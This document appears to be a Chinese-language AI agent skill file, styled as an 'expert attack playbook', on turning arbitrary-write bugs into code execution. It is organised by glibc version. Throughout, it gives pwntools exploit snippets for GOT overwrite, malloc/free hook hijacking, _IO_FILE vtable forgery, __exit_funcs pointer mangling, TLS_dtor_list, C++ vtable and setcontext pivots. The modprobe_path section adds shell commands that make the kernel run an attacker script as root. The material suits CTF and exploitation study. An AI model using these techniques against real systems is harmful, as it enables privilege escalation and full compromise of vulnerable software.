---
name: arbitrary-write-to-rce
description: >-
  任意写转 RCE——拥有任意写原语（堆利用等）时用；覆盖 GOT、malloc/free hook、_IO_FILE vtable、__exit_funcs、TLS_dtor_list、.fini_array、setcontext。
category: pwn
layer: technique
tags: [technique, pwn, arbitrary, write, rce]
---

# 技能：任意写到代码执行——专家攻击剧本

> **AI 加载指令**：任意写原语转代码执行，按 glibc 版本组织——GOT、__malloc_hook/__free_hook、_IO_FILE vtable、__exit_funcs、TLS_dtor_list、_dl_fini、modprobe_path、.fini_array、C++ vtable、setcontext gadget。"最后一公里"技能；常瞄准 glibc 2.34 后已移除的 hook 或遗漏指针混淆。

## 0. 相关路由
- [heap-exploitation](../heap-exploitation/SKILL.md)：堆攻击获得任意写
- [format-string-exploitation](../format-string-exploitation/SKILL.md)：%n 获得任意写
- [stack-overflow-and-rop](../stack-overflow-and-rop/SKILL.md)：基于栈的写入原语
- [binary-protection-bypass](../binary-protection-bypass/SKILL.md)：给定保护配置下哪些目标可用
- [IO_FILE_EXPLOITATION.md](../heap-exploitation/IO_FILE_EXPLOITATION.md)：深入 _IO_FILE 结构利用

## 1. 按 glibc 版本选择目标
| 目标 | < 2.24 | 2.24–2.33 | ≥ 2.34 | 所需知识 |
|---|---|---|---|---|
| GOT 覆写 | 可行(Partial RELRO) | 可行(Partial RELRO) | 可行(Partial RELRO) | 二进制基址 |
| `__malloc_hook` | 可行 | 可行 | **已移除** | libc 基址 |
| `__free_hook` | 可行 | 可行 | **已移除** | libc 基址 |
| `__realloc_hook` | 可行 | 可行 | **已移除** | libc 基址 |
| `_IO_FILE` vtable(直接) | 可行 | vtable 范围检查 | vtable 范围检查 | libc 基址+堆 |
| `_IO_str_jumps` 的 `_IO_FILE` | 不适用 | 可行(2.24–2.27) | 已修补 | libc 基址+堆 |
| `_IO_wfile_jumps` 的 `_IO_FILE` | 不适用 | 可行(≥2.28) | 可行 | libc 基址+堆 |
| `__exit_funcs` | 可行 | 可行 | 可行 | libc 基址+pointer guard |
| `TLS_dtor_list` | 不适用 | 不适用 | 可行 | TLS 地址+pointer guard |
| `_dl_fini`/link_map | 可行 | 可行 | 可行 | ld.so 基址 |
| `modprobe_path`(内核) | 可行 | 可行 | 可行 | 内核基址 |
| `.fini_array` | 可行 | 可行 | 可行 | 二进制基址(若可写) |
| C++ vtable | 可行 | 可行 | 可行 | 对象地址+堆 |
| `setcontext` gadget | 可行 | 可行(2.29 变化) | 可行 | libc 基址 |
| 栈返回地址 | 总是 | 总是 | 总是 | 栈地址 |

## 2. GOT 覆写
替换全局偏移表函数指针。前置 Partial RELRO（`.got.plt` 可写）；Full RELRO 完全阻止。
| 覆写源 | 覆写目标 | 触发条件 |
|---|---|---|
| `printf@GOT` | `system` | 下次 `printf(user_input)`，输入 `/bin/sh` |
| `free@GOT` | `system` | 下次 `free(ptr)`，ptr 指向 `"/bin/sh"` |
| `strlen@GOT` | `system` | 下次 `strlen(user_input)` |
| `atoi@GOT` | `system` | 下次 `atoi(user_input)`，输入 `"sh"` |
| `puts@GOT` | `system` | 下次 `puts(user_input)` |
| `exit@GOT` | `main` 或 gadget | 构造循环多次利用 |
| `__stack_chk_fail@GOT` | `ret` gadget | 使 canary 检查失效 |
```python
from pwn import fmtstr_payload
payload = fmtstr_payload(offset, {elf.got["printf"]: libc.sym["system"]})
# 堆：tcache 投毒在 GOT 地址处分配 chunk → 写 system 地址
```

## 3. __malloc_hook / __free_hook（glibc < 2.34）
```python
write(libc.sym["__malloc_hook"], one_gadget_addr)
io.sendline("%100000c")  # printf 长格式触发内部 malloc
write(libc.sym["__free_hook"], libc.sym["system"])
chunk_data = b"/bin/sh\x00"  # 分配该 chunk 并释放触发
# one_gadget 常需特定寄存器/栈状态；realloc 在调 __realloc_hook 前压栈
write(libc.sym["__realloc_hook"], one_gadget)
write(libc.sym["__malloc_hook"], libc.sym["realloc"] + 2)  # +2/+4/+6 调栈对齐
```

## 4. _IO_FILE vtable
细节见 [IO_FILE_EXPLOITATION.md](../heap-exploitation/IO_FILE_EXPLOITATION.md)。
| glibc | 方法 | vtable 目标 |
|---|---|---|
| < 2.24 | 直接覆写 vtable | 指向伪造表，`__overflow` 偏移放 `system` |
| 2.24–2.27 | `_IO_str_jumps` | 有效范围内；`_IO_str_finish` 调 `_s._free_buffer` |
| ≥ 2.28 | `_IO_wfile_jumps` | 宽字符路径：`_wide_data->_wide_vtable` 不检查范围 |
| ≥ 2.35 | House of Cat | `_IO_wfile_seekoff`→`_IO_switch_to_wget_mode`→调伪造宽字符 vtable |
FSOP：覆写 `_IO_list_all`→指向伪造 FILE；`exit()`/malloc abort 触发→`_IO_flush_all_lockp`→`_IO_OVERFLOW`。

## 5. __exit_funcs / __atexit
exit() 期间调用函数指针链表，每条含 flavor(cxa/on/at)+函数指针，经 pointer guard 混淆：`stored = ROL(ptr ^ __pointer_chk_guard, 0x11)`。
```python
import struct
def mangle(ptr, guard):
    return ((ptr ^ guard) << 0x11 | (ptr ^ guard) >> (64 - 0x11)) & 0xFFFFFFFFFFFFFFFF
# 需 libc 基址 + __pointer_chk_guard(fs:[0x30] 或泄露)；写入 __exit_funcs 条目；exit()/main 返回触发
```
未知 guard：同时覆写函数指针和 guard(TLS `fs:[0x30]`)→guard=0；函数指针=`ROL(target,0x11)`；`ROR(stored,0x11)^0=target`。

## 6. TLS_dtor_list（glibc ≥ 2.34）
2.34 后主要目标；`__call_tls_dtors()` 期间调用，条目 `{ void (*func)(void *), void *obj, void *next }`，func 混淆同 exit_funcs(PTR_DEMANGLE)。位置：TLS 区（x86-64 由 fs 指向），`tls_dtor_list` 是 libc 线程局部变量，通常 `fs:[offset]`——偏移经 libc 符号或爆破找。
```python
# 泄露 TLS 基址（canary 在 fs:[0x28]）→计算 tls_dtor_list 地址
entry = p64(mangled_func_ptr)
entry += p64(arg_value)
entry += p64(0)  # next = NULL
# 条目写入堆，令 tls_dtor_list 指向它；exit()→__call_tls_dtors()→func(obj)
```

## 7. _dl_fini / link_map 破坏
exit() 期间 `_dl_fini` 遍历 link_map 调用 `DT_FINI_ARRAY`：
```c
for each loaded library (link_map entry):
    if l_info[DT_FINI_ARRAY]:
        array = l_addr + l_info[DT_FINI_ARRAY]->d_un.d_ptr
        for each entry in array:
            entry()
```
利用：1. 破坏 `l_addr`(重定位基址)移动 FINI_ARRAY 指针 2. 或破坏 `l_info[DT_FINI_ARRAY]` 指向伪造数组 3. 数组含目标函数指针(system、one_gadget) 4. `exit()`→`_dl_fini`→调用伪造析构函数。优势：无需指针混淆（FINI_ARRAY 指针未混淆）。

## 8. modprobe_path（内核）
覆写内核 `modprobe_path` 以 root 执行命令。
```python
kernel_write(modprobe_path_addr, b"/tmp/x\x00")
# 准备：echo '#!/bin/sh' > /tmp/x ; echo 'cat /flag > /tmp/output' >> /tmp/x ; chmod +x /tmp/x
# 触发：echo -ne '\xff\xff\xff\xff' > /tmp/trigger ; chmod +x /tmp/trigger ; /tmp/trigger
# 内核以 root 调用 modprobe_path("/tmp/x")
```
内核写原语见 [kernel-exploitation](../kernel-exploitation/SKILL.md)。

## 9. .fini_array
含 exit 期间逆序调用的析构函数指针，通常 `[__do_global_dtors_aux, ...]`；覆写第一个条目为目标（main 循环、system RCE）。两阶段：`.fini_array[0]=main`（回环）、`.fini_array[1]=<exploit_func>`；首次退出调 [1] 再调 [0](main)，main 中布置最终利用。限制：Full RELRO 下可能只读。

## 10. C++ vtable 覆写
对象偏移 0 处 vptr→vtable→函数指针数组；覆写 vptr 指向伪造 vtable。布局：`+0x00: vptr → [vtable_entry_0, ...]`；`+0x08: 成员数据`。
```python
fake_vtable = p64(0)  # -0x10 RTTI
fake_vtable += p64(0)  # -0x08 RTTI
fake_vtable += p64(target_func)  # 虚函数 0 → system/one_gadget
fake_vtable += p64(target_func)  # 虚函数 1
# 覆写 vptr 指向 fake_vtable + 0x10（跳过 RTTI）；触发：调用虚函数
```

## 11. setcontext gadget
libc `setcontext` 从 `ucontext_t` 加载寄存器——pivot gadget。
- glibc < 2.29：`setcontext+53` 从 `[rdi+offsets]` 加载；RDI=可控缓冲区指针；设 RSP/RIP 及所有寄存器→完全控制。
- glibc ≥ 2.29：`setcontext+61` 从 `[rdx+offsets]` 加载；须控制 RDX 而非 RDI；需中间 gadget `mov rdx, [rdi+X]; ... ; call/jmp [rdx+Y]`。
- 2.34 前配 __free_hook：`__free_hook=setcontext+61`；`free(chunk)→setcontext(chunk)`，chunk 含伪造 ucontext；设 RSP=ROP 链、RIP=ret→ROP 继续。
- 2.34 后：配 _IO_FILE；vtable 调用将 fp 作第一参数传入→用 gadget 转移到 rdx→setcontext。

## 12. 判据速查
- RELRO：无/Partial→GOT 覆写（printf→system、free→system、atoi→system）；Full RELRO→GOT 只读，改选其他。
- glibc < 2.34：`__free_hook=system`→`free("/bin/sh")`（最简单）；`__malloc_hook=one_gadget`→malloc（满足约束时）；`__realloc_hook`+`__malloc_hook` realloc 技巧调栈对齐。
- glibc ≥ 2.34：知 pointer guard(`fs:[0x30]`)→`__exit_funcs`/`TLS_dtor_list`；否→先覆写 guard 为 0 再打 exit_funcs；`_IO_FILE`+`_IO_wfile_jumps`(House of Apple 2/Cat，需 libc 基址+堆+可控 FILE)；`_dl_fini` link_map(需 ld.so 基址)；`.fini_array`(若可写，需二进制基址，无 PIE 或已泄露)。
- 任意版本：栈返回地址（已知栈地址）、C++ vtable（C++ 对象）。
- 内核写：`modprobe_path`（内核→root 最简单）、`core_pattern`(`/proc/sys/kernel/core_pattern`)、覆写 `cred` 结构。
- 读→写→执行串链：setcontext→pivot RSP→ROP；<2.29 用 `setcontext+53`(RDI)，≥2.29 用 `setcontext+61`(RDX，需 `mov rdx, [rdi]`)。
